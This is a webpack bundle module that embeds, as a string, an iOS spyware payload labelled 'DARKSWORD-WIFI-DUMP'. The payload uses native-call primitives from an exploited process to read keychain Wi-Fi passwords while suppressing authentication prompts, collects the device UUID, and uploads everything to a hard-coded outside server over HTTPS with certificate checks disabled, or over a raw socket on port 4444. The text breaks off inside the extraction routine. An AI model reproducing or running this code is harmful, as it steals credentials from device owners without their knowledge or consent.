// pe_main_modules_2.js
(() => {
globalThis.__webpack_modules__["./node_modules/raw-loader/dist/cjs.js!./src/wifi_password_dump.js"] =
/*!*************************************************************************!*\
  !*** ./node_modules/raw-loader/dist/cjs.js!./src/wifi_password_dump.js ***!
  \*************************************************************************/
/***/ ((__unused_webpack_module, __webpack_exports__, __webpack_require__) => {

__webpack_require__.r(__webpack_exports__);
/* harmony export */ __webpack_require__.d(__webpack_exports__, {
/* harmony export */   "default": () => (__WEBPACK_DEFAULT_EXPORT__)
/* harmony export */ });
/* harmony default export */ const __WEBPACK_DEFAULT_EXPORT__ = ("// WiFi Password Dump Payload\n// Runs under wifid context which has keychain access for WiFi passwords\n// Sends WiFi credentials via HTTPS POST\n\n// Server configuration\nconst SERVER_HOST = \"sqwas.shapelie.com\";\nconst SERVER_PORT = 8881;\nconst USE_HTTPS = true;\n\nclass Native {\n\t\n\tstatic #baseAddr;\n\tstatic #dlsymAddr;\n\tstatic #memcpyAddr;\n\tstatic #mallocAddr;\n\tstatic #oinvAddr;\n\t\n\tstatic mem = 0n;\n\tstatic memSize = 0x4000;\n\t\n\tstatic #argMem = 0n;\n\tstatic #argMemPtr = 0n;\n\tstatic #argMemPtrStr = 0n;\n\tstatic #argPtr = 0n;\n\tstatic #argPtrPtr = 0n;\n\tstatic #argPtrStrPtr = 0n;\n\n\tstatic #dlsymCache = {};\n\t\n\tstatic init() {\n\t\tconst buff = new BigUint64Array(nativeCallBuff);\n\t\tthis.#baseAddr = buff[20];\n\t\tthis.#dlsymAddr = buff[21];\n\t\tthis.#memcpyAddr = buff[22];\n\t\tthis.#mallocAddr = buff[23];\n\t\tthis.#oinvAddr = buff[24];\n\t\t\n\t\tthis.mem = this.#nativeCallAddr(this.#mallocAddr, BigInt(this.memSize));\n\t\tthis.#argMem = this.#nativeCallAddr(this.#mallocAddr, 0x1000n);\n\t\tthis.#argMemPtr = this.#nativeCallAddr(this.#mallocAddr, 0x1000n);\n\t\tthis.#argMemPtrStr = this.#nativeCallAddr(this.#mallocAddr, 0x1000n);\n\t\tthis.#argPtr = this.#argMem;\n\t\tthis.#argPtrPtr = this.#argMemPtr;\n\t\tthis.#argPtrStrPtr = this.#argMemPtrStr;\n\t}\n\t\n\tstatic write(ptr, buff) {\n\t\tif (!ptr) return false;\n\t\tlet buff8 = new Uint8Array(nativeCallBuff);\n\t\tlet offs = 0;\n\t\tlet left = buff.byteLength;\n\t\twhile (left) {\n\t\t\tlet len = left;\n\t\t\tif (len > 0x1000) len = 0x1000;\n\t\t\tbuff8.set(new Uint8Array(buff, offs, len), 0x1000);\n\t\t\tthis.#nativeCallAddr(this.#memcpyAddr, ptr + BigInt(offs), this.#baseAddr + 0x1000n, BigInt(len));\n\t\t\tleft -= len;\n\t\t\toffs += len;\n\t\t}\n\t\treturn true;\n\t}\n\t\n\tstatic read(ptr, length) {\n\t\tif (!ptr) return null;\n\t\tlet buff = new ArrayBuffer(length);\n\t\tlet buff8 = new Uint8Array(buff);\n\t\tlet offs = 0;\n\t\tlet left = length;\n\t\twhile (left) {\n\t\t\tlet len = left;\n\t\t\tif (len > 0x1000) len = 0x1000;\n\t\t\tthis.#nativeCallAddr(this.#memcpyAddr, this.#baseAddr + 0x1000n, ptr + BigInt(offs), BigInt(len));\n\t\t\tbuff8.set(new Uint8Array(nativeCallBuff, 0x1000, len), offs);\n\t\t\tleft -= len;\n\t\t\toffs += len;\n\t\t}\n\t\treturn buff;\n\t}\n\t\n\tstatic readPtr(ptr) {\n\t\tlet buff = this.read(ptr, 8);\n\t\tconst view = new DataView(buff);\n\t\treturn view.getBigUint64(0, true);\n\t}\n\t\n\tstatic read32(ptr) {\n\t\tlet buff = this.read(ptr, 4);\n\t\tconst view = new DataView(buff);\n\t\treturn view.getInt32(0, true);\n\t}\n\t\n\tstatic write64(ptr, value) {\n\t\tconst buff = new ArrayBuffer(8);\n\t\tconst view = new DataView(buff);\n\t\tview.setBigUint64(0, value, true);\n\t\tthis.write(ptr, buff);\n\t}\n\t\n\tstatic readString(ptr, len=1024) {\n\t\tlet buff = this.read(ptr, len);\n\t\treturn this.bytesToString(buff, false);\n\t}\n\t\n\tstatic writeString(ptr, str) {\n\t\tconst buff = this.stringToBytes(str, true);\n\t\tthis.write(ptr, buff);\n\t}\n\t\n\tstatic callSymbol(name, x0, x1, x2, x3, x4, x5, x6, x7) {\n\t\tthis.#argPtr = this.#argMem;\n\t\tx0 = this.#toNative(x0);\n\t\tx1 = this.#toNative(x1);\n\t\tx2 = this.#toNative(x2);\n\t\tx3 = this.#toNative(x3);\n\t\tx4 = this.#toNative(x4);\n\t\tx5 = this.#toNative(x5);\n\t\tx6 = this.#toNative(x6);\n\t\tx7 = this.#toNative(x7);\n\t\tlet ret = this.#nativeCallSymbol(name, x0, x1, x2, x3, x4, x5, x6, x7);\n\t\tthis.#argPtr = this.#argMem;\n\t\treturn ret;\n\t}\n\n\tstatic bytesToString(bytes, includeNullChar=true) {\n\t\tlet bytes8 = new Uint8Array(bytes);\n\t\tlet str = \"\";\n\t\tfor (let i=0; i<bytes8.length; i++) {\n\t\t\tif (!includeNullChar && !bytes8[i]) break;\n\t\t\tstr += String.fromCharCode(bytes8[i]);\n\t\t}\n\t\treturn str;\n\t}\n\t\n\tstatic stringToBytes(str, nullTerminated=false) {\n\t\tlet buff = new ArrayBuffer(str.length + (nullTerminated ? 1 : 0));\n\t\tlet s8 = new Uint8Array(buff);\n\t\tfor (let i=0; i<str.length; i++)\n\t\t\ts8[i] = str.charCodeAt(i);\n\t\tif (nullTerminated) s8[str.length] = 0x0;\n\t\treturn s8.buffer;\n\t}\n\t\n\tstatic #toNative(value) {\n\t\tif (!value) return 0n;\n\t\tif (typeof value === 'string') {\n\t\t\tif (value.length >= 0x1000) return 0n;\n\t\t\tlet ptr = this.#argPtr;\n\t\t\tthis.writeString(ptr, value);\n\t\t\tthis.#argPtr += BigInt(value.length + 1);\n\t\t\treturn ptr;\n\t\t}\n\t\telse if (typeof value === 'bigint') return value;\n\t\telse return BigInt(value);\n\t}\n\n\tstatic #dlsym(name) {\n\t\tif (!name) return 0n;\n\t\tlet addr = this.#dlsymCache[name];\n\t\tif (addr) return addr;\n\t\tconst RTLD_DEFAULT = 0xfffffffffffffffen;\n\t\tconst nameBytes = this.stringToBytes(name, true);\n\t\tlet buff8 = new Uint8Array(nativeCallBuff);\n\t\tbuff8.set(new Uint8Array(nameBytes), 0x1000);\n\t\taddr = this.#nativeCallAddr(this.#dlsymAddr, RTLD_DEFAULT, this.#baseAddr + 0x1000n);\n\t\tif (addr) this.#dlsymCache[name] = addr;\n\t\treturn addr;\n\t}\n\t\n\tstatic #nativeCallAddr(addr, x0=0n, x1=0n, x2=0n, x3=0n, x4=0n, x5=0n, x6=0n, x7=0n) {\n\t\tlet buff = new BigInt64Array(nativeCallBuff);\n\t\tbuff[0] = addr;\n\t\tbuff[100] = x0;\n\t\tbuff[101] = x1;\n\t\tbuff[102] = x2;\n\t\tbuff[103] = x3;\n\t\tbuff[104] = x4;\n\t\tbuff[105] = x5;\n\t\tbuff[106] = x6;\n\t\tbuff[107] = x7;\n\t\tinvoker();\n\t\treturn buff[200];\n\t}\n\t\n\tstatic #nativeCallSymbol(name, ...args) {\n\t\tconst funcAddr = this.#dlsym(name);\n\t\tconst ret64 = this.#nativeCallAddr(funcAddr, ...args);\n\t\tif (ret64 < 0xffffffffn && ret64 > -0xffffffffn) return Number(ret64);\n\t\treturn ret64;\n\t}\n}\n\n// ============================================================================\n// Configuration\n// ============================================================================\n\nconst TAG = \"DARKSWORD-WIFI-DUMP\";\nconst OUTPUT_FILE = \"/tmp/wifi_passwords.txt\";\n\n// ============================================================================\n// CoreFoundation Helpers\n// ============================================================================\n\nfunction createCFString(str) {\n\treturn Native.callSymbol(\"CFStringCreateWithCString\", 0n, str, 0x08000100);\n}\n\nfunction cfStringToJS(cfStr) {\n\tif (!cfStr || cfStr === 0n) return \"\";\n\t\n\t// Try CFStringGetCStringPtr first (fast path)\n\tconst cstrPtr = Native.callSymbol(\"CFStringGetCStringPtr\", cfStr, 0x08000100);\n\tif (cstrPtr && cstrPtr !== 0n) {\n\t\treturn Native.readString(cstrPtr, 256).replace(/\\0/g, '');\n\t}\n\t\n\t// Fallback to CFStringGetCString\n\tconst bufLen = 512;\n\tconst buf = Native.callSymbol(\"malloc\", bufLen);\n\tif (!buf || buf === 0n) return \"\";\n\t\n\ttry {\n\t\tconst result = Native.callSymbol(\"CFStringGetCString\", cfStr, buf, bufLen, 0x08000100);\n\t\tif (result) {\n\t\t\treturn Native.readString(buf, bufLen).replace(/\\0/g, '');\n\t\t}\n\t} finally {\n\t\tNative.callSymbol(\"free\", buf);\n\t}\n\t\n\treturn \"\";\n}\n\nfunction cfDataToString(cfData) {\n\tif (!cfData || cfData === 0n) return \"\";\n\t\n\tconst length = Number(Native.callSymbol(\"CFDataGetLength\", cfData));\n\tif (length <= 0 || length > 1024) return \"\";\n\t\n\tconst dataPtr = Native.callSymbol(\"CFDataGetBytePtr\", cfData);\n\tif (!dataPtr || dataPtr === 0n) return \"\";\n\t\n\tconst data = Native.read(dataPtr, length);\n\tif (!data) return \"\";\n\t\n\tconst bytes = new Uint8Array(data);\n\tlet str = \"\";\n\tfor (let i = 0; i < bytes.length; i++) {\n\t\tif (bytes[i] === 0) break;\n\t\tstr += String.fromCharCode(bytes[i]);\n\t}\n\treturn str;\n}\n\nfunction getCFBooleanTrue() {\n\tconst addr = Native.callSymbol(\"dlsym\", 0xfffffffffffffffen, \"kCFBooleanTrue\");\n\tif (addr && addr !== 0n) {\n\t\treturn Native.readPtr(addr);\n\t}\n\treturn 0n;\n}\n\nfunction getCFDictKeyCallbacks() {\n\treturn Native.callSymbol(\"dlsym\", 0xfffffffffffffffen, \"kCFTypeDictionaryKeyCallBacks\");\n}\n\nfunction getCFDictValueCallbacks() {\n\treturn Native.callSymbol(\"dlsym\", 0xfffffffffffffffen, \"kCFTypeDictionaryValueCallBacks\");\n}\n\n// ============================================================================\n// Device UUID\n// ============================================================================\n\nfunction getDeviceUUID() {\n\ttry {\n\t\tconst iokitHandle = Native.callSymbol(\"dlopen\", \"/System/Library/Frameworks/IOKit.framework/IOKit\", 1);\n\t\tconst cfHandle = Native.callSymbol(\"dlopen\", \"/System/Library/Frameworks/CoreFoundation.framework/CoreFoundation\", 1);\n\t\t\n\t\tif (!iokitHandle || iokitHandle === 0n) return \"unknown-device\";\n\t\t\n\t\tconst serviceNamePtr = Native.callSymbol(\"malloc\", 32);\n\t\tNative.writeString(serviceNamePtr, \"IOPlatformExpertDevice\");\n\t\t\n\t\tconst matchingDict = Native.callSymbol(\"IOServiceMatching\", serviceNamePtr);\n\t\tNative.callSymbol(\"free\", serviceNamePtr);\n\t\t\n\t\tif (!matchingDict || matchingDict === 0n) return \"unknown-device\";\n\t\t\n\t\tconst platformExpert = Native.callSymbol(\"IOServiceGetMatchingService\", 0n, matchingDict);\n\t\tif (!platformExpert || platformExpert === 0n) return \"unknown-device\";\n\t\t\n\t\tconst uuidKeyPtr = Native.callSymbol(\"malloc\", 32);\n\t\tNative.writeString(uuidKeyPtr, \"IOPlatformUUID\");\n\t\tconst uuidKeyCFStr = Native.callSymbol(\"CFStringCreateWithCString\", 0n, uuidKeyPtr, 0x08000100);\n\t\tNative.callSymbol(\"free\", uuidKeyPtr);\n\t\t\n\t\tif (!uuidKeyCFStr || uuidKeyCFStr === 0n) {\n\t\t\tNative.callSymbol(\"IOObjectRelease\", platformExpert);\n\t\t\treturn \"unknown-device\";\n\t\t}\n\t\t\n\t\tconst uuidCFStr = Native.callSymbol(\"IORegistryEntryCreateCFProperty\", \n\t\t\tplatformExpert, uuidKeyCFStr, 0n, 0n);\n\t\tNative.callSymbol(\"CFRelease\", uuidKeyCFStr);\n\t\t\n\t\tif (!uuidCFStr || uuidCFStr === 0n) {\n\t\t\tNative.callSymbol(\"IOObjectRelease\", platformExpert);\n\t\t\treturn \"unknown-device\";\n\t\t}\n\t\t\n\t\tlet uuid = \"\";\n\t\tconst cstrPtr = Native.callSymbol(\"CFStringGetCStringPtr\", uuidCFStr, 0x08000100);\n\t\tif (cstrPtr && cstrPtr !== 0n) {\n\t\t\tuuid = Native.readString(cstrPtr, 256).replace(/\\0/g, '').trim();\n\t\t}\n\t\t\n\t\tif (!uuid) {\n\t\t\tconst uuidBuf = Native.callSymbol(\"malloc\", 256);\n\t\t\tconst result = Native.callSymbol(\"CFStringGetCString\", uuidCFStr, uuidBuf, 256, 0x08000100);\n\t\t\tif (result) {\n\t\t\t\tuuid = Native.readString(uuidBuf, 256).replace(/\\0/g, '').trim();\n\t\t\t}\n\t\t\tNative.callSymbol(\"free\", uuidBuf);\n\t\t}\n\t\t\n\t\tNative.callSymbol(\"CFRelease\", uuidCFStr);\n\t\tNative.callSymbol(\"IOObjectRelease\", platformExpert);\n\t\t\n\t\treturn uuid || \"unknown-device\";\n\t} catch (e) {\n\t\treturn \"unknown-device\";\n\t}\n}\n\n// ============================================================================\n// HTTPS POST - Send WiFi Passwords Directly\n// ============================================================================\n\nfunction sendWiFiPasswordsViaHTTPS(passwords) {\n\t\n\ttry {\n\t\t// Get device UUID\n\t\tconst deviceUUID = getDeviceUUID();\n\t\t\n\t\t// Build content\n\t\tlet content = \"=== WiFi Passwords ===\\n\";\n\t\tcontent += \"Generated: \" + new Date().toISOString() + \"\\n\";\n\t\tcontent += \"Device: \" + deviceUUID + \"\\n\";\n\t\tcontent += \"Total: \" + passwords.length + \" networks\\n\\n\";\n\t\t\n\t\tfor (const p of passwords) {\n\t\t\tcontent += \"SSID Hash: \" + p.ssid + \"\\n\";\n\t\t\tcontent += \"Password: \" + p.password + \"\\n\";\n\t\t\tcontent += \"---\\n\";\n\t\t}\n\t\t\n\t\t// Base64 encode\n\t\tconst contentBytes = Native.stringToBytes(content, false);\n\t\tconst base64Data = base64Encode(contentBytes);\n\t\t\n\t\t// Build JSON payload (same format as file_downloader.js)\n\t\tconst jsonPayload = JSON.stringify({\n\t\t\tpath: \"/private/var/tmp/wifi_passwords.txt\",\n\t\t\tcategory: \"credentials\",\n\t\t\tdescription: \"WiFi Passwords\",\n\t\t\tsize: content.length,\n\t\t\tdeviceUUID: deviceUUID,\n\t\t\tdata: base64Data\n\t\t});\n\t\t\n\t\t// Build HTTP request\n\t\tconst httpRequest = \n\t\t\t\"POST /upload HTTP/1.1\\r\\n\" +\n\t\t\t\"Host: \" + SERVER_HOST + \":\" + SERVER_PORT + \"\\r\\n\" +\n\t\t\t\"Content-Type: application/json\\r\\n\" +\n\t\t\t\"Content-Length: \" + jsonPayload.length + \"\\r\\n\" +\n\t\t\t\"Connection: close\\r\\n\" +\n\t\t\t\"\\r\\n\" +\n\t\t\tjsonPayload;\n\t\t\n\t\t// Load CoreFoundation for streams\n\t\tNative.callSymbol(\"dlopen\", \"/System/Library/Frameworks/CoreFoundation.framework/CoreFoundation\", 1);\n\t\tNative.callSymbol(\"dlopen\", \"/System/Library/Frameworks/CFNetwork.framework/CFNetwork\", 1);\n\t\t\n\t\t// Create CFString for host\n\t\tconst hostCFStr = createCFString(SERVER_HOST);\n\t\tif (!hostCFStr || hostCFStr === 0n) {\n\t\t\treturn false;\n\t\t}\n\t\t\n\t\t// Create stream pair\n\t\tconst readStreamPtr = Native.callSymbol(\"malloc\", 8n);\n\t\tconst writeStreamPtr = Native.callSymbol(\"malloc\", 8n);\n\t\tNative.write64(readStreamPtr, 0n);\n\t\tNative.write64(writeStreamPtr, 0n);\n\t\t\n\t\tNative.callSymbol(\"CFStreamCreatePairWithSocketToHost\", 0n, hostCFStr, SERVER_PORT, readStreamPtr, writeStreamPtr);\n\t\t\n\t\tconst writeStream = Native.readPtr(writeStreamPtr);\n\t\tconst readStream = Native.readPtr(readStreamPtr);\n\t\t\n\t\tNative.callSymbol(\"free\", readStreamPtr);\n\t\tNative.callSymbol(\"free\", writeStreamPtr);\n\t\tNative.callSymbol(\"CFRelease\", hostCFStr);\n\t\t\n\t\tif (!writeStream || writeStream === 0n) {\n\t\t\treturn false;\n\t\t}\n\t\t\n\t\tif (USE_HTTPS) {\n\t\t\t// Enable TLS\n\t\t\tconst kCFStreamPropertySSLSettings = Native.callSymbol(\"dlsym\", 0xfffffffffffffffen, \"kCFStreamPropertySSLSettings\");\n\t\t\tconst kCFStreamSSLLevel = Native.callSymbol(\"dlsym\", 0xfffffffffffffffen, \"kCFStreamSSLLevel\");\n\t\t\tconst kCFStreamSocketSecurityLevelNegotiatedSSL = Native.callSymbol(\"dlsym\", 0xfffffffffffffffen, \"kCFStreamSocketSecurityLevelNegotiatedSSL\");\n\t\t\tconst kCFStreamSSLValidatesCertificateChain = Native.callSymbol(\"dlsym\", 0xfffffffffffffffen, \"kCFStreamSSLValidatesCertificateChain\");\n\t\t\t\n\t\t\tif (kCFStreamPropertySSLSettings && kCFStreamPropertySSLSettings !== 0n) {\n\t\t\t\tconst sslSettings = Native.callSymbol(\"CFDictionaryCreateMutable\", 0n, 2, \n\t\t\t\t\tNative.callSymbol(\"dlsym\", 0xfffffffffffffffen, \"kCFTypeDictionaryKeyCallBacks\"),\n\t\t\t\t\tNative.callSymbol(\"dlsym\", 0xfffffffffffffffen, \"kCFTypeDictionaryValueCallBacks\"));\n\t\t\t\t\n\t\t\t\tif (sslSettings && sslSettings !== 0n) {\n\t\t\t\t\t// Disable cert validation for self-signed\n\t\t\t\t\tconst kCFBooleanFalse = Native.readPtr(Native.callSymbol(\"dlsym\", 0xfffffffffffffffen, \"kCFBooleanFalse\"));\n\t\t\t\t\tif (kCFStreamSSLValidatesCertificateChain && kCFBooleanFalse) {\n\t\t\t\t\t\tNative.callSymbol(\"CFDictionarySetValue\", sslSettings, \n\t\t\t\t\t\t\tNative.readPtr(kCFStreamSSLValidatesCertificateChain), kCFBooleanFalse);\n\t\t\t\t\t}\n\t\t\t\t\t\n\t\t\t\t\tNative.callSymbol(\"CFWriteStreamSetProperty\", writeStream, \n\t\t\t\t\t\tNative.readPtr(kCFStreamPropertySSLSettings), sslSettings);\n\t\t\t\t\tNative.callSymbol(\"CFReadStreamSetProperty\", readStream, \n\t\t\t\t\t\tNative.readPtr(kCFStreamPropertySSLSettings), sslSettings);\n\t\t\t\t\tNative.callSymbol(\"CFRelease\", sslSettings);\n\t\t\t\t}\n\t\t\t}\n\t\t\t\n\t\t\t// Set security level\n\t\t\tif (kCFStreamSSLLevel && kCFStreamSocketSecurityLevelNegotiatedSSL) {\n\t\t\t\tNative.callSymbol(\"CFWriteStreamSetProperty\", writeStream,\n\t\t\t\t\tNative.readPtr(kCFStreamSSLLevel), Native.readPtr(kCFStreamSocketSecurityLevelNegotiatedSSL));\n\t\t\t\tNative.callSymbol(\"CFReadStreamSetProperty\", readStream,\n\t\t\t\t\tNative.readPtr(kCFStreamSSLLevel), Native.readPtr(kCFStreamSocketSecurityLevelNegotiatedSSL));\n\t\t\t}\n\t\t}\n\t\t\n\t\t// Open streams\n\t\tconst writeOpen = Native.callSymbol(\"CFWriteStreamOpen\", writeStream);\n\t\tconst readOpen = Native.callSymbol(\"CFReadStreamOpen\", readStream);\n\t\t\n\t\tif (!writeOpen || !readOpen) {\n\t\t\tif (writeStream) Native.callSymbol(\"CFRelease\", writeStream);\n\t\t\tif (readStream) Native.callSymbol(\"CFRelease\", readStream);\n\t\t\treturn false;\n\t\t}\n\t\t\n\t\t// Wait for connection\n\t\tlet attempts = 0;\n\t\twhile (attempts < 50) {\n\t\t\tconst canWrite = Native.callSymbol(\"CFWriteStreamCanAcceptBytes\", writeStream);\n\t\t\tif (canWrite) break;\n\t\t\tNative.callSymbol(\"usleep\", 100000); // 100ms\n\t\t\tattempts++;\n\t\t}\n\t\t\n\t\tif (attempts >= 50) {\n\t\t\tNative.callSymbol(\"CFRelease\", writeStream);\n\t\t\tNative.callSymbol(\"CFRelease\", readStream);\n\t\t\treturn false;\n\t\t}\n\t\t\n\t\t\n\t\t// Send data\n\t\tconst requestBytes = Native.stringToBytes(httpRequest, false);\n\t\tconst dataPtr = Native.callSymbol(\"malloc\", BigInt(requestBytes.byteLength));\n\t\tNative.write(dataPtr, requestBytes);\n\t\t\n\t\tlet totalSent = 0;\n\t\tconst totalLen = requestBytes.byteLength;\n\t\t\n\t\twhile (totalSent < totalLen) {\n\t\t\tconst canWrite = Native.callSymbol(\"CFWriteStreamCanAcceptBytes\", writeStream);\n\t\t\tif (!canWrite) {\n\t\t\t\tNative.callSymbol(\"usleep\", 10000);\n\t\t\t\tcontinue;\n\t\t\t}\n\t\t\t\n\t\t\tconst remaining = totalLen - totalSent;\n\t\t\tconst chunkSize = remaining > 4096 ? 4096 : remaining;\n\t\t\tconst written = Native.callSymbol(\"CFWriteStreamWrite\", writeStream, \n\t\t\t\tdataPtr + BigInt(totalSent), BigInt(chunkSize));\n\t\t\t\n\t\t\tif (Number(written) <= 0) {\n\t\t\t\tbreak;\n\t\t\t}\n\t\t\t\n\t\t\ttotalSent += Number(written);\n\t\t}\n\t\t\n\t\tNative.callSymbol(\"free\", dataPtr);\n\t\t\n\t\t// Wait briefly for response\n\t\tNative.callSymbol(\"usleep\", 500000); // 500ms\n\t\t\n\t\t// Cleanup\n\t\tNative.callSymbol(\"CFRelease\", writeStream);\n\t\tNative.callSymbol(\"CFRelease\", readStream);\n\t\t\n\t\treturn totalSent === totalLen;\n\t\t\n\t} catch (e) {\n\t\treturn false;\n\t}\n}\n\n// Raw socket HTTP (no TLS) - might bypass CFStream sandbox restrictions\nfunction sendWiFiPasswordsViaHTTP(passwords) {\n\t\n\ttry {\n\t\tconst deviceUUID = getDeviceUUID();\n\t\t\n\t\t// Build content\n\t\tlet content = \"=== WiFi Passwords ===\\n\";\n\t\tcontent += \"Generated: \" + new Date().toISOString() + \"\\n\";\n\t\tcontent += \"Device: \" + deviceUUID + \"\\n\";\n\t\tcontent += \"Total: \" + passwords.length + \" networks\\n\\n\";\n\t\t\n\t\tfor (const p of passwords) {\n\t\t\tcontent += \"SSID Hash: \" + p.ssid + \"\\n\";\n\t\t\tcontent += \"Password: \" + p.password + \"\\n\";\n\t\t\tcontent += \"---\\n\";\n\t\t}\n\t\t\n\t\tconst contentBytes = Native.stringToBytes(content, false);\n\t\tconst base64Data = base64Encode(contentBytes);\n\t\t\n\t\tconst jsonPayload = JSON.stringify({\n\t\t\tpath: \"/private/var/tmp/wifi_passwords.txt\",\n\t\t\tcategory: \"credentials\",\n\t\t\tdescription: \"WiFi Passwords\",\n\t\t\tsize: content.length,\n\t\t\tdeviceUUID: deviceUUID,\n\t\t\tdata: base64Data\n\t\t});\n\t\t\n\t\t// Create socket\n\t\tconst AF_INET = 2;\n\t\tconst SOCK_STREAM = 1;\n\t\tconst socket = Native.callSymbol(\"socket\", AF_INET, SOCK_STREAM, 0);\n\t\t\n\t\tif (Number(socket) < 0) {\n\t\t\treturn false;\n\t\t}\n\t\t\n\t\t\n\t\t// Build sockaddr_in (use port 4444 for HTTP - matches server)\n\t\tconst HTTP_PORT = 4444;\n\t\tconst addr = Native.callSymbol(\"malloc\", 16);\n\t\tconst addrBuf = new ArrayBuffer(16);\n\t\tconst addrView = new DataView(addrBuf);\n\t\taddrView.setUint8(0, 16);  // sin_len\n\t\taddrView.setUint8(1, AF_INET);  // sin_family\n\t\taddrView.setUint16(2, Native.callSymbol(\"htons\", HTTP_PORT), false);  // sin_port\n\t\t\n\t\t// Parse IP address\n\t\tconst ipParts = SERVER_HOST.split('.');\n\t\taddrView.setUint8(4, parseInt(ipParts[0]));\n\t\taddrView.setUint8(5, parseInt(ipParts[1]));\n\t\taddrView.setUint8(6, parseInt(ipParts[2]));\n\t\taddrView.setUint8(7, parseInt(ipParts[3]));\n\t\t\n\t\tNative.write(addr, addrBuf);\n\t\t\n\t\t// Connect\n\t\tconst connectResult = Native.callSymbol(\"connect\", socket, addr, 16);\n\t\tNative.callSymbol(\"free\", addr);\n\t\t\n\t\tif (Number(connectResult) < 0) {\n\t\t\tNative.callSymbol(\"close\", socket);\n\t\t\treturn false;\n\t\t}\n\t\t\n\t\t\n\t\t// Build HTTP request\n\t\tconst httpRequest = \n\t\t\t\"POST /upload HTTP/1.1\\r\\n\" +\n\t\t\t\"Host: \" + SERVER_HOST + \":\" + HTTP_PORT + \"\\r\\n\" +\n\t\t\t\"Content-Type: application/json\\r\\n\" +\n\t\t\t\"Content-Length: \" + jsonPayload.length + \"\\r\\n\" +\n\t\t\t\"Connection: close\\r\\n\" +\n\t\t\t\"\\r\\n\" +\n\t\t\tjsonPayload;\n\t\t\n\t\t// Send\n\t\tconst requestBytes = Native.stringToBytes(httpRequest, false);\n\t\tconst dataPtr = Native.callSymbol(\"malloc\", BigInt(requestBytes.byteLength));\n\t\tNative.write(dataPtr, requestBytes);\n\t\t\n\t\tconst sent = Native.callSymbol(\"send\", socket, dataPtr, BigInt(requestBytes.byteLength), 0);\n\t\tNative.callSymbol(\"free\", dataPtr);\n\t\tNative.callSymbol(\"close\", socket);\n\t\t\n\t\treturn Number(sent) === requestBytes.byteLength;\n\t\t\n\t} catch (e) {\n\t\treturn false;\n\t}\n}\n\nfunction base64Encode(arrayBuffer) {\n\tconst bytes = new Uint8Array(arrayBuffer);\n\tconst chars = \"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/\";\n\tlet result = \"\";\n\t\n\tfor (let i = 0; i < bytes.length; i += 3) {\n\t\tconst b1 = bytes[i];\n\t\tconst b2 = i + 1 < bytes.length ? bytes[i + 1] : 0;\n\t\tconst b3 = i + 2 < bytes.length ? bytes[i + 2] : 0;\n\t\t\n\t\tresult += chars[b1 >> 2];\n\t\tresult += chars[((b1 & 3) << 4) | (b2 >> 4)];\n\t\tresult += i + 1 < bytes.length ? chars[((b2 & 15) << 2) | (b3 >> 6)] : \"=\";\n\t\tresult += i + 2 < bytes.length ? chars[b3 & 63] : \"=\";\n\t}\n\t\n\treturn result;\n}\n\n// ============================================================================\n// WiFi Password Extraction\n// ============================================================================\n\nfunction extractWiFiPasswords() {\n\tconst passwords = [];\n\t\n\t\n\t// Create query dictionary\n\tconst keyCallbacks = getCFDictKeyCallbacks();\n\tconst valueCallbacks = getCFDictValueCallbacks();\n\t\n\tlet queryDict;\n\tif (keyCallbacks && valueCallbacks && keyCallbacks !== 0n && valueCallbacks !== 0n) {\n\t\tqueryDict = Native.callSymbol(\"CFDictionaryCreateMutable\", 0n, 0, keyCallbacks, valueCallbacks);\n\t} else {\n\t\tqueryDict = Native.callSymbol(\"CFDictionaryCreateMutable\", 0n, 0, 0n, 0n);\n\t}\n\t\n\tif (!queryDict || queryDict === 0n) {\n\t\treturn passwords;\n\t}\n\t\n\ttry {\n\t\t// Security framework constants\n\t\tconst kSecClass = createCFString(\"class\");\n\t\tconst kSecClassGenericPassword = createCFString(\"genp\");\n\t\tconst kSecReturnAttributes = createCFString(\"r_Attributes\");\n\t\tconst kSecReturnData = createCFString(\"r_Data\");\n\t\tconst kSecMatchLimit = createCFString(\"m_Limit\");\n\t\tconst kSecMatchLimitAll = createCFString(\"m_LimitAll\");\n\t\t\n\t\t// IMPORTANT: Disable authentication UI - silently fail instead of prompting user\n\t\tconst kSecUseAuthenticationUI = createCFString(\"u_AuthUI\");\n\t\tconst kSecUseAuthenticationUIFail = createCFString(\"u_AuthUIF\");\n\t\tconst kSecAttrAccessGroup = createCFString(\"agrp\");\n\t\tconst kCFBooleanTrue = getCFBooleanTrue();\n\t\t\n\t\t// Result keys\n\t\tconst kSecAttrService = createCFString(\"svce\");\n\t\tconst kSecAttrAccount = createCFString(\"acct\");\n\t\tconst kResultDataKey = createCFString(\"v_Data\");\n\t\t\n\t\tif (!kSecClass || !kSecClassGenericPassword || !kCFBooleanTrue) {\n\t\t\treturn passwords;\n\t\t}\n\t\t\n\t\t// Query specifically for AirPort service (WiFi passwords)\n\t\tconst kSecAttrServiceKey = createCFString(\"svce\");\n\t\tconst airportService = createCFString(\"AirPort\");\n\t\t\n\t\t// First, query ALL generic passwords to see what wifid can access\n\t\tNative.callSymbol(\"CFDictionarySetValue\", queryDict, kSecClass, kSecClassGenericPassword);\n\t\tNative.callSymbol(\"CFDictionarySetValue\", queryDict, kSecReturnAttributes, kCFBooleanTrue);\n\t\tNative.callSymbol(\"CFDictionarySetValue\", queryDict, kSecReturnData, kCFBooleanTrue);\n\t\tNative.callSymbol(\"CFDictionarySetValue\", queryDict, kSecMatchLimit, kSecMatchLimitAll);\n\t\t\n\t\t// IMPORTANT: Disable authentication UI prompts - silently fail for protected items\n\t\tNative.callSymbol(\"CFDictionarySetValue\", queryDict, kSecUseAuthenticationUI, kSecUseAuthenticationUIFail);\n\t\t\n\t\t// Query without AirPort filter first to see total accessible items\n\t\tconst allResultPtr = Native.callSymbol(\"malloc\", 8n);\n\t\tif (allResultPtr && allResultPtr !== 0n) {\n\t\t\tNative.write64(allResultPtr, 0n);\n\t\t\tconst allStatus = Native.callSymbol(\"SecItemCopyMatching\", queryDict, allResultPtr);\n\t\t\tconst allStatusNum = Number(allStatus);\n\t\t\tlet allSigned = allStatusNum > 0x7FFFFFFF ? allStatusNum - 0x100000000 : allStatusNum;\n\t\t\t\n\t\t\tif (allSigned === 0) {\n\t\t\t\tconst allResults = Native.readPtr(allResultPtr);\n\t\t\t\tif (allResults && allResults !== 0n) {\n\t\t\t\t\tconst allCount = Number(Native.callSymbol(\"CFArrayGetCount\", allResults));\n\t\t\t\t\t\n\t\t\t\t\t// Scan all items for WiFi passwords - be very defensive\n\t\t\t\t\t// Skip the ALL query for now - just use AirPort query which works\n\t\t\t\t\t// Skip the ALL query loop - it causes crashes on some items\n\t\t\t\t\t// Just 